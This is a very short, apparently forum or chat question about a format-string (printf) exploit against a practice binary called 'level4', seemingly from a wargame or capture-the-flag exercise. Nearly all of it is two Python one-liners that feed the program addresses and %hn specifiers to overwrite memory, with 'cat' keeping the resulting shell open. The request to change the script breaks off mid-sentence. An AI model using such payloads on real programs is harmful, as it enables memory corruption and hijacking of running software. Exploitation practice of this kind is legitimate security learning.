

(python -c 'print("\x10\x98\x04\x08" + "\x12\x98\x04\x08" + "%21820c" + "%12$hn" + "%43966c" + "%13$hn")'; cat) | ./level4


This was the script for a previous printf attack, can you change it now where

(python -c 'print("\x10\x98\x04\x08" + "\x12\x98\x04\x08" + "%21820c" + "%10$hn" + "%43966c" + "%11$hn")'; cat) | ./level4